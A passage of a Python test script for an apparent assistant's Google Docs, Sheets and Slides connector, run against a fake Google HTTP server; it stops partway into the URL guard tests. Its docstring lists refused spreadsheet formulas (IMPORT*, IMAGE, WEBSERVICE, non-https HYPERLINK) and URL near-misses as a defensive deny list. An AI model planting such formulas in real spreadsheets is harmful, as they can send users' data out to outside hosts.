"""T188 / Wishlist 16: Google Docs, Sheets and Slides connector + per-connector Google guard tests.

Covers:
  1. Per-connector guard table in core/rivia_google.py (all 13 allowed shapes + near misses:
     encoded slashes, //, .., @host, ports, fragments, other hosts, other methods, extra Drive fields,
     Drive list/upload/delete/share/permissions/copy/export/batch, backup file id, History Ledger id,
     id from chat, cross-kind id, wider Drive scopes, non-installed files connector).
  2. Gmail and Calendar unchanged by the guard (still work on their own paths, blocked from Drive/Docs/drive.file).
  3. Main path end-to-end through a fake Google HTTP layer: create, list, read, and edit one Doc
     (headings, paragraphs, lists, tables), one Sheet (rows + safe formulas), and one Slide deck.
  4. Clash handling: Docs & Slides requiredRevisionId mismatch -> re-read and report clash;
     Sheets current-values comparison before write -> clash without overwriting.
  5. Formula refusals (IMPORT*, IMAGE, WEBSERVICE, non-https HYPERLINK, nested) and raw request refusals.
  6. Card text, trust ladder (starts at Confirm card, raisable, edit after outside text always gets a card),
     outside-text fencing on read, no delete/share/move.
  7. SERVICE_DISABLED -> one plain sentence naming the API to turn on.
  8. Limits: 100,000 chars, 5,000 cells, 40 slides, 20 creates/day.
  9. Not connected / missing drive.file scope.
 10. No file content or token in any log (today.db, core.db connector_pending, replies).
 11. Connector code passes core/rivia_connectors.py AST allow-list.

Throwaway RIVIA_DIR, HOME and fake Google HTTP; never touches ~/rivia, ~/.rivia or real Google.
    python tests/test_docs_connector.py
"""
import json
import os
import re
import shutil
import sqlite3
import sys
import tempfile
import time
import urllib.parse

TMP = tempfile.mkdtemp()
DOT = os.path.join(TMP, "dot")
os.makedirs(DOT, mode=0o700)
RIVIA_DIR = os.path.join(TMP, "rivia")
os.makedirs(os.path.join(RIVIA_DIR, "logs"), exist_ok=True)
os.makedirs(os.path.join(RIVIA_DIR, "state"), exist_ok=True)
TOKEN_FILE = os.path.join(DOT, "google_token.json")

os.environ.update(
    HOME=TMP,
    RIVIA_DIR=RIVIA_DIR,
    RIVIA_HOME=RIVIA_DIR,
    RIVIA_DOTDIR=DOT,
    RIVIA_DB=os.path.join(TMP, "auth.db"),
    RIVIA_ADMIN_TOKEN_PATH=os.path.join(DOT, "admin.token"),
    RIVIA_GOOGLE_TOKEN_PATH=TOKEN_FILE,
    RIVIA_SIGNIN_CHECK="0",
    RIVIA_BODY_COLLECTOR="0",
    RIVIA_DREAM="0",
    RIVIA_CONNECTORS="1",
)
for _k in ("RIVIA_CONNECTORS_DIR", "RIVIA_APPS_DIR", "RIVIA_TRUST_KILL"):
    os.environ.pop(_k, None)

import _paths  # noqa: E402
_paths.add_code_to_path()

import rivia_appkit as kit  # noqa: E402
import rivia_connector_settings as csettings  # noqa: E402
import rivia_connectors as connectors  # noqa: E402
import rivia_google as google  # noqa: E402
import rivia_registry as reg  # noqa: E402
import rivia_skills as skills  # noqa: E402
import rivia_taint as taint  # noqa: E402
import rivia_toggles as toggles  # noqa: E402
import rivia_trust as trust  # noqa: E402

FAILED = []
CHECKS = 0


def ok(cond, label):
    global CHECKS
    CHECKS += 1
    if cond:
        print("  ok ·", label)
    else:
        print("FAIL ·", label)
        FAILED.append(label)


FAKE_ACCESS = "ya29.fake-access-token-secret-xyz987"
FAKE_REFRESH = "1//fake-refresh-token-secret-abc123"
SCOPE_DRIVE_FILE = google.SCOPE_DRIVE_FILE
SCOPE_GMAIL = "https://www.googleapis.com/auth/gmail.readonly"
SCOPE_CAL_R = google.SCOPE_READ
SCOPE_CAL_W = "https://www.googleapis.com/auth/calendar.events.owned"


def save_fake_tokens(scopes):
    google.save_tokens({
        "refresh_token": FAKE_REFRESH,
        "access_token": FAKE_ACCESS,
        "expiry": int(time.time()) + 3600,
        "scope": " ".join(scopes),
        "token_type": "Bearer",
    })


# ---------- Stateful Fake Google (Docs, Sheets, Slides, Drive metadata) ----------

class FakeGoogle:
    """In-memory fake for Docs, Sheets, Slides and Drive metadata endpoints."""

    def __init__(self):
        self.calls = []
        self.seq = 0
        self.docs = {}     # id -> {"title", "rev", "elements": [dict]}
        self.sheets = {}   # id -> {"title", "sheet_names": [...], "values": {sheet: [[...]]}}
        self.slides = {}   # id -> {"title", "rev", "slides": [{"objectId", "title_id", "body_id", "title", "bullets"}]}
        self.trashed = set()
        self.force_clash_once = set()   # file_ids that bump revision on next batchUpdate
        self.service_disabled_host = None

    def _next_id(self, prefix):
        self.seq += 1
        return "%s_rivia_%04d" % (prefix, self.seq)

    def _doc_json(self, doc_id):
        d = self.docs[doc_id]
        content = []
        idx = 1
        for el in d["elements"]:
            if el["kind"] == "paragraph":
                txt = el["text"] + "\n"
                p = {
                    "startIndex": idx,
                    "endIndex": idx + len(txt),
                    "paragraph": {
                        "elements": [{"startIndex": idx, "endIndex": idx + len(txt), "textRun": {"content": txt}}],
                        "paragraphStyle": {"namedStyleType": el.get("style", "NORMAL_TEXT")},
                    },
                }
                if el.get("bullet"):
                    p["paragraph"]["bullet"] = {"listId": "kix.list1"}
                content.append(p)
                idx += len(txt)
            elif el["kind"] == "table":
                t_start = idx
                idx += 1
                trows = []
                for row in el["rows"]:
                    tcells = []
                    for cell_txt in row:
                        c_start = idx
                        txt = cell_txt + "\n"
                        tcells.append({
                            "startIndex": c_start,
                            "endIndex": c_start + len(txt),
                            "content": [{
                                "startIndex": c_start,
                                "endIndex": c_start + len(txt),
                                "paragraph": {
                                    "elements": [{"textRun": {"content": txt}}],
                                    "paragraphStyle": {"namedStyleType": "NORMAL_TEXT"},
                                },
                            }],
                        })
                        idx += len(txt)
                    trows.append({"tableCells": tcells})
                content.append({"startIndex": t_start, "endIndex": idx, "table": {"tableRows": trows}})
        if not content:
            content.append({
                "startIndex": 1,
                "endIndex": 2,
                "paragraph": {
                    "elements": [{"startIndex": 1, "endIndex": 2, "textRun": {"content": "\n"}}],
                    "paragraphStyle": {"namedStyleType": "NORMAL_TEXT"},
                },
            })
        return {"documentId": doc_id, "title": d["title"], "revisionId": "rev_%d" % d["rev"], "body": {"content": content}}

    def _apply_doc_batch(self, doc_id, reqs):
        d = self.docs[doc_id]
        # Simple linear model supporting our structured requests (insertText, deleteContentRange,
        # updateParagraphStyle, createParagraphBullets, insertTable, replaceAllText).
        for req in reqs:
            if "deleteContentRange" in req:
                rng = req["deleteContentRange"]["range"]
                si, ei = rng["startIndex"], rng["endIndex"]
                # Map indices against current doc layout
                snap = self._doc_json(doc_id)["body"]["content"]
                if si == 1 and ei >= snap[-1]["endIndex"] - 1:
                    d["elements"] = []
                else:
                    # Paragraph-level delete
                    for i, el_json in enumerate(snap):
                        if el_json["startIndex"] == si and i < len(d["elements"]) and d["elements"][i]["kind"] == "paragraph":
                            d["elements"][i]["text"] = ""
                            break
            elif "insertText" in req:
                loc = req["insertText"]["location"]["index"]
                txt = req["insertText"]["text"]
                # Check if loc targets a table cell
                snap = self._doc_json(doc_id)["body"]["content"]
                placed = False
                for i, el_json in enumerate(snap):
                    if "table" in el_json and i < len(d["elements"]):
                        for r_i, r_obj in enumerate(el_json["table"]["tableRows"]):
                            for c_i, c_obj in enumerate(r_obj["tableCells"]):
                                if c_obj["content"][0]["startIndex"] == loc:
                                    d["elements"][i]["rows"][r_i][c_i] = txt + d["elements"][i]["rows"][r_i][c_i]
                                    placed = True
                                    break
                            if placed:
                                break
                    elif "paragraph" in el_json and el_json["startIndex"] == loc and i < len(d["elements"]) and d["elements"][i]["kind"] == "paragraph" and d["elements"][i]["text"] == "":
                        d["elements"][i]["text"] = txt.rstrip("\n")
                        placed = True
                    if placed:
                        break
                if not placed:
                    for line in txt.split("\n"):
                        if line:
                            d["elements"].append({"kind": "paragraph", "text": line, "style": "NORMAL_TEXT", "bullet": False})
            elif "updateParagraphStyle" in req:
                rng = req["updateParagraphStyle"]["range"]
                style = req["updateParagraphStyle"]["paragraphStyle"]["namedStyleType"]
                snap = self._doc_json(doc_id)["body"]["content"]
                for i, el_json in enumerate(snap):
                    if i < len(d["elements"]) and d["elements"][i]["kind"] == "paragraph":
                        if el_json["startIndex"] >= rng["startIndex"] and el_json["endIndex"] <= rng["endIndex"]:
                            d["elements"][i]["style"] = style
            elif "createParagraphBullets" in req:
                rng = req["createParagraphBullets"]["range"]
                snap = self._doc_json(doc_id)["body"]["content"]
                for i, el_json in enumerate(snap):
                    if i < len(d["elements"]) and d["elements"][i]["kind"] == "paragraph":
                        if el_json["startIndex"] >= rng["startIndex"] and el_json["endIndex"] <= rng["endIndex"]:
                            d["elements"][i]["bullet"] = True
            elif "insertTable" in req:
                r = req["insertTable"]["rows"]
                c = req["insertTable"]["columns"]
                d["elements"].append({"kind": "table", "rows": [["" for _ in range(c)] for _ in range(r)]})
            elif "replaceAllText" in req:
                find = req["replaceAllText"]["containsText"]["text"]
                repl = req["replaceAllText"]["replaceText"]
                for el in d["elements"]:
                    if el["kind"] == "paragraph":
                        el["text"] = el["text"].replace(find, repl)
        d["rev"] += 1

    def _slides_json(self, pres_id):
        p = self.slides[pres_id]
        sl_list = []
        for sl in p["slides"]:
            pes = []
            if sl.get("title_id"):
                pes.append({
                    "objectId": sl["title_id"],
                    "shape": {
                        "placeholder": {"type": "TITLE"},
                        "text": {"textElements": [{"textRun": {"content": sl["title"]}}]},
                    },
                })
            if sl.get("body_id"):
                pes.append({
                    "objectId": sl["body_id"],
                    "shape": {
                        "placeholder": {"type": "BODY"},
                        "text": {"textElements": [{"textRun": {"content": "\n".join(sl["bullets"])}}]},
                    },
                })
            sl_list.append({"objectId": sl["objectId"], "pageElements": pes})
        return {"presentationId": pres_id, "title": p["title"], "revisionId": "srev_%d" % p["rev"], "slides": sl_list}

    def _apply_slides_batch(self, pres_id, reqs):
        p = self.slides[pres_id]
        by_box = {}
        for sl in p["slides"]:
            if sl.get("title_id"):
                by_box[sl["title_id"]] = (sl, "title")
            if sl.get("body_id"):
                by_box[sl["body_id"]] = (sl, "bullets")
        for req in reqs:
            if "createSlide" in req:
                cs = req["createSlide"]
                sid = cs["objectId"]
                tid = None
                bid = None
                for m in cs.get("placeholderIdMappings") or ():
                    if m["layoutPlaceholder"]["type"] == "TITLE":
                        tid = m["objectId"]
                    elif m["layoutPlaceholder"]["type"] == "BODY":
                        bid = m["objectId"]
                sl = {"objectId": sid, "title_id": tid, "body_id": bid, "title": "", "bullets": []}
                p["slides"].append(sl)
                if tid:
                    by_box[tid] = (sl, "title")
                if bid:
                    by_box[bid] = (sl, "bullets")
            elif "deleteObject" in req:
                oid = req["deleteObject"]["objectId"]
                p["slides"] = [s for s in p["slides"] if s["objectId"] != oid]
            elif "deleteText" in req:
                oid = req["deleteText"]["objectId"]
                if oid in by_box:
                    sl, field = by_box[oid]
                    sl[field] = "" if field == "title" else []
            elif "insertText" in req:
                oid = req["insertText"]["objectId"]
                txt = req["insertText"]["text"]
                if oid in by_box:
                    sl, field = by_box[oid]
                    if field == "title":
                        sl["title"] = txt
                    else:
                        sl["bullets"] = [ln for ln in txt.splitlines() if ln]
            elif "replaceAllText" in req:
                find = req["replaceAllText"]["containsText"]["text"]
                repl = req["replaceAllText"]["replaceText"]
                for sl in p["slides"]:
                    sl["title"] = sl["title"].replace(find, repl)
                    sl["bullets"] = [b.replace(find, repl) for b in sl["bullets"]]
        p["rev"] += 1

    def _parse_sheet_range(self, raw_range):
        rng = urllib.parse.unquote(raw_range)
        if "!" in rng:
            sh, cells = rng.split("!", 1)
            sh = sh.strip("'")
        else:
            sh, cells = rng.strip("'"), ""
        m = re.match(r"^([A-Za-z]+)(\d+)(?::([A-Za-z]+)(\d+))?$", cells)
        if not m:
            return sh, None
        def col_i(s):
            n = 0
            for ch in s.upper():
                n = n * 26 + (ord(ch) - ord("A") + 1)
            return n - 1
        c1 = col_i(m.group(1))
        r1 = int(m.group(2)) - 1
        c2 = col_i(m.group(3)) if m.group(3) else c1
        r2 = int(m.group(4)) - 1 if m.group(4) else r1
        return sh, (r1, c1, r2, c2)

    def __call__(self, method, url, headers, data, connect_timeout, read_timeout):
        self.calls.append((method, url, json.loads(data.decode()) if data else None))
        u = urllib.parse.urlsplit(url)
        host = u.hostname
        path = u.path
        body = json.loads(data.decode()) if data else None

        if self.service_disabled_host and host == self.service_disabled_host:
            err = {
                "error": {
                    "code": 403,
                    "message": "API has not been used in project 12345 before or it is disabled.",
                    "status": "PERMISSION_DENIED",
                    "details": [{"@type": "type.googleapis.com/google.rpc.ErrorInfo", "reason": "SERVICE_DISABLED"}],
                }
            }
            return 403, {}, json.dumps(err).encode()

        # Gmail / Calendar pass-through for guard-unchanged tests
        if host == "www.googleapis.com" and (path.startswith("/gmail/") or path.startswith("/calendar/")):
            return 200, {}, json.dumps({"ok": True, "path": path}).encode()

        # Drive metadata
        if host == "www.googleapis.com" and path.startswith("/drive/v3/files/"):
            fid = path.rsplit("/", 1)[-1]
            if fid in self.docs:
                title, mime, link = self.docs[fid]["title"], "application/vnd.google-apps.document", "https://docs.google.com/document/d/%s/edit" % fid
            elif fid in self.sheets:
                title, mime, link = self.sheets[fid]["title"], "application/vnd.google-apps.spreadsheet", "https://docs.google.com/spreadsheets/d/%s/edit" % fid
            elif fid in self.slides:
                title, mime, link = self.slides[fid]["title"], "application/vnd.google-apps.presentation", "https://docs.google.com/presentation/d/%s/edit" % fid
            else:
                return 404, {}, json.dumps({"error": {"code": 404, "message": "not found"}}).encode()
            return 200, {}, json.dumps({
                "id": fid, "name": title, "mimeType": mime,
                "trashed": fid in self.trashed, "modifiedTime": "2026-12-22T15:00:00Z", "webViewLink": link,
            }).encode()

        # Docs
        if host == "docs.googleapis.com":
            if method == "POST" and path == "/v1/documents":
                fid = self._next_id("doc")
                self.docs[fid] = {"title": (body or {}).get("title", "Untitled"), "rev": 1, "elements": []}
                return 200, {}, json.dumps(self._doc_json(fid)).encode()
            if method == "GET" and path.startswith("/v1/documents/"):
                fid = path.rsplit("/", 1)[-1]
                if fid not in self.docs:
                    return 404, {}, b'{"error":{"code":404}}'
                return 200, {}, json.dumps(self._doc_json(fid)).encode()
            if method == "POST" and path.endswith(":batchUpdate"):
                fid = path.split("/")[3][:-len(":batchUpdate")]
                if fid not in self.docs:
                    return 404, {}, b'{"error":{"code":404}}'
                if fid in self.force_clash_once:
                    self.force_clash_once.remove(fid)
                    self.docs[fid]["rev"] += 1
                    self.docs[fid]["elements"].append({"kind": "paragraph", "text": "Jordan edited this meanwhile", "style": "NORMAL_TEXT", "bullet": False})
                want_rev = ((body or {}).get("writeControl") or {}).get("requiredRevisionId")
                cur_rev = "rev_%d" % self.docs[fid]["rev"]
                if want_rev and want_rev != cur_rev:
                    return 400, {}, json.dumps({
                        "error": {"code": 400, "status": "FAILED_PRECONDITION",
                                  "message": "The requiredRevisionId does not match the current revision."}
                    }).encode()
                self._apply_doc_batch(fid, (body or {}).get("requests") or [])
                return 200, {}, json.dumps({
                    "documentId": fid, "writeControl": {"requiredRevisionId": "rev_%d" % self.docs[fid]["rev"]}
                }).encode()

        # Sheets
        if host == "sheets.googleapis.com":
            if method == "POST" and path == "/v4/spreadsheets":
                fid = self._next_id("sheet")
                title = ((body or {}).get("properties") or {}).get("title", "Untitled")
                snames = [s["properties"]["title"] for s in ((body or {}).get("sheets") or [])] or ["Sheet1"]
                self.sheets[fid] = {"title": title, "sheet_names": snames, "values": {s: [] for s in snames}}
                return 200, {}, json.dumps({
                    "spreadsheetId": fid,
                    "properties": {"title": title},
                    "sheets": [{"properties": {"title": s}} for s in snames],
                }).encode()
            parts = path.split("/")[1:]
            if method == "GET" and len(parts) == 3:
                fid = parts[2]
                if fid not in self.sheets:
                    return 404, {}, b'{"error":{"code":404}}'
                s = self.sheets[fid]
                return 200, {}, json.dumps({
                    "spreadsheetId": fid,
                    "properties": {"title": s["title"]},
                    "sheets": [{"properties": {"title": n}} for n in s["sheet_names"]],
                }).encode()
            if method == "POST" and len(parts) == 3 and parts[2].endswith(":batchUpdate"):
                fid = parts[2][:-len(":batchUpdate")]
                if fid not in self.sheets:
                    return 404, {}, b'{"error":{"code":404}}'
                return 200, {}, json.dumps({"spreadsheetId": fid, "replies": []}).encode()
            if len(parts) == 5 and parts[3] == "values":
                fid = parts[2]
                if fid not in self.sheets:
                    return 404, {}, b'{"error":{"code":404}}'
                s = self.sheets[fid]
                raw_rng = parts[4]
                if method == "POST" and raw_rng.endswith(":append"):
                    sh, _box = self._parse_sheet_range(raw_rng[:-len(":append")])
                    s["values"].setdefault(sh, []).extend((body or {}).get("values") or [])
                    return 200, {}, json.dumps({"spreadsheetId": fid, "updates": {"updatedRows": len((body or {}).get("values") or [])}}).encode()
                sh, box = self._parse_sheet_range(raw_rng)
                grid = s["values"].setdefault(sh, [])
                if method == "GET":
                    if box is None:
                        vals = [list(r) for r in grid]
                    else:
                        r1, c1, r2, c2 = box
                        vals = []
                        for r in range(r1, r2 + 1):
                            if r < len(grid):
                                row = grid[r]
                                vals.append([row[c] if c < len(row) else "" for c in range(c1, c2 + 1)])
                            else:
                                vals.append([])
                    return 200, {}, json.dumps({"range": urllib.parse.unquote(raw_rng), "values": vals}).encode()
                if method == "PUT":
                    new_rows = (body or {}).get("values") or []
                    if box is None:
                        s["values"][sh] = [list(r) for r in new_rows]
                    else:
                        r1, c1, _r2, _c2 = box
                        for dr, row in enumerate(new_rows):
                            rr = r1 + dr
                            while len(grid) <= rr:
                                grid.append([])
                            for dc, val in enumerate(row):
                                cc = c1 + dc
                                while len(grid[rr]) <= cc:
                                    grid[rr].append("")
                                grid[rr][cc] = val
                    return 200, {}, json.dumps({"spreadsheetId": fid, "updatedRange": urllib.parse.unquote(raw_rng)}).encode()

        # Slides
        if host == "slides.googleapis.com":
            if method == "POST" and path == "/v1/presentations":
                fid = self._next_id("slides")
                self.slides[fid] = {
                    "title": (body or {}).get("title", "Untitled"),
                    "rev": 1,
                    "slides": [{"objectId": "blank_init_1", "title_id": "t0", "body_id": "b0", "title": "", "bullets": []}],
                }
                return 200, {}, json.dumps(self._slides_json(fid)).encode()
            if method == "GET" and path.startswith("/v1/presentations/"):
                fid = path.rsplit("/", 1)[-1]
                if fid not in self.slides:
                    return 404, {}, b'{"error":{"code":404}}'
                return 200, {}, json.dumps(self._slides_json(fid)).encode()
            if method == "POST" and path.endswith(":batchUpdate"):
                fid = path.split("/")[3][:-len(":batchUpdate")]
                if fid not in self.slides:
                    return 404, {}, b'{"error":{"code":404}}'
                if fid in self.force_clash_once:
                    self.force_clash_once.remove(fid)
                    self.slides[fid]["rev"] += 1
                    self.slides[fid]["slides"][0]["title"] = "Jordan edited slide 1"
                want_rev = ((body or {}).get("writeControl") or {}).get("requiredRevisionId")
                cur_rev = "srev_%d" % self.slides[fid]["rev"]
                if want_rev and want_rev != cur_rev:
                    return 400, {}, json.dumps({
                        "error": {"code": 400, "status": "FAILED_PRECONDITION",
                                  "message": "Presentation revision mismatch."}
                    }).encode()
                self._apply_slides_batch(fid, (body or {}).get("requests") or [])
                return 200, {}, json.dumps({
                    "presentationId": fid, "writeControl": {"requiredRevisionId": "srev_%d" % self.slides[fid]["rev"]}
                }).encode()

        return 400, {}, json.dumps({"error": {"code": 400, "message": "Unhandled fake endpoint"}}).encode()


FAKE = FakeGoogle()
ORIG_HTTP = google.CONNECTOR_HTTP
google.CONNECTOR_HTTP = FAKE

save_fake_tokens([SCOPE_CAL_R, SCOPE_DRIVE_FILE, SCOPE_GMAIL, SCOPE_CAL_W])

# =============================================================================
print("1. Connector load, allow-list, manifest, no delete/share/move, REVIEWED_ACTING_TOOLS")
# =============================================================================
files_folder = os.path.join(str(_paths.CODE), "connectors", "files")
try:
    connectors.check_connector_imports(files_folder)
    ast_ok = True
except ValueError as e:
    ast_ok = False
    print("   AST error:", e)
ok(ast_ok, "connectors/files passes the core/rivia_connectors.py AST allow-list")

loaded = {r["name"]: r for r in connectors.load_all()}
ok("files" in loaded and loaded["files"]["ok"] is True, "files connector loads cleanly: %s" % loaded.get("files"))
ok(connectors.connector_google_scopes("files") == [], "files manifest requests NO new Google scopes (uses existing drive.file)")
tool_names = set(loaded["files"]["tools"])
ok(tool_names == {"files_list", "files_create", "files_read", "files_edit"},
   "exactly the 4 tools registered (no delete, share, or move): %s" % sorted(tool_names))
ok("files" in trust.REVIEWED_ACTING_TOOLS and trust.REVIEWED_ACTING_TOOLS["files"] == frozenset({"files_create", "files_edit"}),
   "files_create and files_edit are in REVIEWED_ACTING_TOOLS under 'files'")
ok(not skills.hard("tool:files_create") and not skills.hard("tool:files_edit"),
   "installed files_create and files_edit are raisable via the trust ladder (not hard-capped)")

toggles.set_switch("connector.files", True, door="app_button", note="test")
# Verify acting tools start LOCKED until unlocked, then start at mode 1 (Confirm card)
ok(reg.call_tool_guarded("files_create", {"kind": "doc", "title": "Locked"}) == {"ok": False, "code": "locked"},
   "files_create starts locked by default")
ok(reg.call_tool_guarded("files_edit", {"file": "x", "change": {"op": "append", "text": "y"}}) == {"ok": False, "code": "locked"},
   "files_edit starts locked by default")
csettings.set_unlocked("files", "files_create", True, door="app_button", note="test")
csettings.set_unlocked("files", "files_edit", True, door="app_button", note="test")
ok(connectors._tool_mode("files_create") == 1 and connectors._tool_mode("files_edit") == 1,
   "after unlock, files_create and files_edit start at mode 1 (Confirm card)")


def confirm_tool(tool, args):
    """Run an acting tool expecting a Confirm card, then confirm as Jordan (app_button)."""
    card = reg.call_tool_guarded(tool, args)
    ok(card.get("ok") is True and card.get("status") == "needs_confirm" and card.get("confirm_id"),
       "%s shows Confirm card: %s" % (tool, card.get("summary")))
    st, rep = connectors.decide_pending(card["confirm_id"], "confirm", door="app_button")
    return card, st, rep


# =============================================================================
print("2. Main path: create, list, read and edit one Doc, one Sheet, and one Slide deck")
# =============================================================================
SECRET_DOC_BODY = "PrivateDocBodyMarker_9911"
SECRET_SHEET_CELL = "PrivateSheetCellMarker_8822"
SECRET_SLIDE_BULLET = "PrivateSlideBulletMarker_7733"

# --- Doc ---
doc_content = {
    "blocks": [
        {"type": "heading", "level": 1, "text": "Project Plan"},
        {"type": "paragraph", "text": "First paragraph overview."},
        {"type": "paragraph", "text": SECRET_DOC_BODY},
        {"type": "list", "items": ["Buy milk", "Pack bag"]},
        {"type": "table", "rows": [["Item", "Qty"], ["Apples", "4"]]},
    ]
}
card_doc, st_doc, rep_doc = confirm_tool("files_create", {"kind": "doc", "title": "Trip Plan", "content": doc_content, "chat_id": "chat_42"})
ok(st_doc == 200 and rep_doc["state"] == "confirmed", "Doc create confirmed: %s" % rep_doc)
ok("Trip Plan" in card_doc["summary"] and "heading" in card_doc["summary"] and SECRET_DOC_BODY not in card_doc["summary"],
   "Doc create card shows title and structure, never body text: %s" % card_doc["summary"])

lst = reg.call_tool_guarded("files_list", {})
ok(lst["ok"] is True and lst["count"] == 1 and lst["files"][0]["title"] == "Trip Plan" and lst["files"][0]["chat_id"] == "chat_42",
   "files_list shows created Doc with chat_id: %s" % lst)
doc_id = lst["files"][0]["id"]

taint.clear()
rd_doc = reg.call_tool_guarded("files_read", {"file": "Trip Plan"})
ok(rd_doc["ok"] is True and rd_doc["untrusted"] is True and rd_doc["source"] == "files"
   and "outside text" in rd_doc["outside_text_notice"].lower() and taint.is_tainted(),
   "files_read on Doc returns outside-text fencing and marks taint")
ok(any(b["type"] == "heading" and b["text"] == "Project Plan" for b in rd_doc["blocks"])
   and any(b["type"] == "list" and b["items"] == ["Buy milk", "Pack bag"] for b in rd_doc["blocks"])
   and any(b["type"] == "table" and b["rows"] == [["Item", "Qty"], ["Apples", "4"]] for b in rd_doc["blocks"]),
   "files_read parses headings, paragraphs, lists, and tables: %s" % rd_doc["blocks"])

# Edit Doc (replace paragraph 2, then append)
card_ed, st_ed, rep_ed = confirm_tool("files_edit", {"file": doc_id, "change": {"op": "replace_paragraph", "index": 2, "text": "Updated second paragraph"}})
ok("Trip Plan" in card_ed["summary"] and "Replace paragraph 2" in card_ed["summary"],
   "Doc edit card shows title and plain change summary: %s" % card_ed["summary"])
ok("(after reading outside text)" in card_ed["summary"],
   "Doc edit after files_read carries outside-text taint prefix on card: %s" % card_ed["summary"])
ok(st_ed == 200 and rep_ed["state"] == "confirmed", "Doc edit confirmed: %s" % rep_ed)
rd_doc2 = reg.call_tool_guarded("files_read", {"file": doc_id})
ok("Updated second paragraph" in rd_doc2["text"] and "First paragraph overview." not in rd_doc2["text"],
   "re-read Doc reflects paragraph replacement: %s" % rd_doc2["text"])

# Verify writeControl.requiredRevisionId was sent on Doc batchUpdate
doc_batch_calls = [b for m, u, b in FAKE.calls if m == "POST" and ("/v1/documents/%s:batchUpdate" % doc_id) in u]
ok(any(isinstance(b, dict) and b.get("writeControl", {}).get("requiredRevisionId") for b in doc_batch_calls),
   "Doc edit sends writeControl.requiredRevisionId")

# --- Sheet ---
sheet_content = {
    "sheet_name": "Budget",
    "rows": [
        ["Item", "Cost", "Link"],
        [SECRET_SHEET_CELL, 15, '=HYPERLINK("https://example.com/item", "Receipt")'],
        ["Snacks", 10, ""],
        ["Total", "=SUM(B2:B3)", ""],
    ],
}
card_sh, st_sh, rep_sh = confirm_tool("files_create", {"kind": "sheet", "title": "Monthly Budget", "content": sheet_content})
ok(st_sh == 200 and rep_sh["state"] == "confirmed" and "Monthly Budget" in card_sh["summary"] and "4 rows" in card_sh["summary"],
   "Sheet create confirmed with row count on card: %s %s" % (card_sh["summary"], rep_sh))
sheet_id = reg.call_tool_guarded("files_list", {"kind": "sheet"})["files"][0]["id"]

rd_sh = reg.call_tool_guarded("files_read", {"file": "Monthly Budget"})
ok(rd_sh["ok"] is True and rd_sh["untrusted"] is True and len(rd_sh["rows"]) == 4 and rd_sh["rows"][3][1] == "=SUM(B2:B3)",
   "Sheet read returns rows and safe formulas fenced as outside text: %s" % rd_sh["rows"])

card_sh_app, st_sh_app, rep_sh_app = confirm_tool(
    "files_edit",
    {"file": sheet_id, "change": {"op": "append_rows", "sheet_name": "Budget", "rows": [["Coffee", 5, ""], ["Tea", 4, ""]]}},
)
ok("Add 2 rows" in card_sh_app["summary"] and st_sh_app == 200 and rep_sh_app["state"] == "confirmed",
   "Sheet append_rows confirmed with 'Add 2 rows' card: %s" % card_sh_app["summary"])
rd_sh2 = reg.call_tool_guarded("files_read", {"file": sheet_id})
ok(len(rd_sh2["rows"]) == 6 and rd_sh2["rows"][4][0] == "Coffee", "Sheet re-read reflects appended rows")

# Sheet update_range with matching expected values
card_sh_upd, st_sh_upd, rep_sh_upd = confirm_tool(
    "files_edit",
    {"file": sheet_id, "change": {
        "op": "update_range",
        "range": "Budget!A3:B3",
        "expected_values": [["Snacks", 10]],
        "rows": [["Fruit", 12]],
    }},
)
ok(st_sh_upd == 200 and rep_sh_upd["state"] == "confirmed", "Sheet update_range succeeds when values match: %s" % rep_sh_upd)
rd_sh3 = reg.call_tool_guarded("files_read", {"file": sheet_id, "sheet_range": "Budget!A3:B3"})
ok(rd_sh3["rows"] == [["Fruit", 12]], "Sheet re-read reflects updated range: %s" % rd_sh3["rows"])

# --- Slides ---
slides_content = {
    "slides": [
        {"title": "Intro", "bullets": ["Welcome", SECRET_SLIDE_BULLET]},
        {"title": "Next Steps", "bullets": ["Ship it"]},
    ]
}
card_sl, st_sl, rep_sl = confirm_tool("files_create", {"kind": "slides", "title": "Weekly Deck", "content": slides_content})
ok(st_sl == 200 and rep_sl["state"] == "confirmed" and "Weekly Deck" in card_sl["summary"] and "2 slides" in card_sl["summary"],
   "Slides create confirmed with slide count on card: %s" % card_sl["summary"])
slides_id = reg.call_tool_guarded("files_list", {"kind": "slides"})["files"][0]["id"]

rd_sl = reg.call_tool_guarded("files_read", {"file": "Weekly Deck"})
ok(rd_sl["ok"] is True and rd_sl["untrusted"] is True and rd_sl["slide_count"] == 2
   and rd_sl["slides"][0]["title"] == "Intro" and SECRET_SLIDE_BULLET in rd_sl["slides"][0]["bullets"],
   "Slides read returns title + bullets per slide fenced as outside text: %s" % rd_sl["slides"])

card_sl_ed, st_sl_ed, rep_sl_ed = confirm_tool(
    "files_edit",
    {"file": slides_id, "change": {"op": "update_slide", "slide": 2, "title": "Launch Plan", "bullets": ["Test", "Deploy"]}},
)
ok("Update slide 2" in card_sl_ed["summary"] and st_sl_ed == 200 and rep_sl_ed["state"] == "confirmed",
   "Slides update_slide confirmed: %s" % card_sl_ed["summary"])
rd_sl2 = reg.call_tool_guarded("files_read", {"file": slides_id})
ok(rd_sl2["slides"][1]["title"] == "Launch Plan" and rd_sl2["slides"][1]["bullets"] == ["Test", "Deploy"],
   "Slides re-read reflects updated slide 2: %s" % rd_sl2["slides"])

slides_batch_calls = [b for m, u, b in FAKE.calls if m == "POST" and ("/v1/presentations/%s:batchUpdate" % slides_id) in u]
ok(any(isinstance(b, dict) and b.get("writeControl", {}).get("requiredRevisionId") for b in slides_batch_calls),
   "Slides edit sends writeControl.requiredRevisionId")

# =============================================================================
print("3. Guard table: every allowed shape and every near-miss (zero network calls on refusals)")
# =============================================================================
# Seed a fake backup-state.db with backup & History Ledger IDs to prove they can NEVER be touched!
BACKUP_FILE_ID = "backup_live_db_9999"
LEDGER_FILE_ID = "history_ledger_8888"
CHAT_PASTED_ID = "pasted_from_chat_7777"
bcon = sqlite3.connect(os.path.join(RIVIA_DIR, "backup-state.db"))
bcon.execute("create table if not exists files(name text primary key, drive_id text)")
bcon.execute("insert into files values ('core.db', ?), ('history_ledger', ?)", (BACKUP_FILE_ID, LEDGER_FILE_ID))
bcon.commit()
bcon.close()

cv_f = connectors._CURRENT_CONNECTOR.set("files")
cv_k = connectors._CURRENT_KIND.set("acts")
try:
    # Every allowed shape for 'files' succeeds
    allowed_cases = [
        ("POST", "https://docs.googleapis.com/v1/documents", None, {"title": "GuardDoc"}),
        ("GET", "https://docs.googleapis.com/v1/documents/%s" % doc_id, None, None),
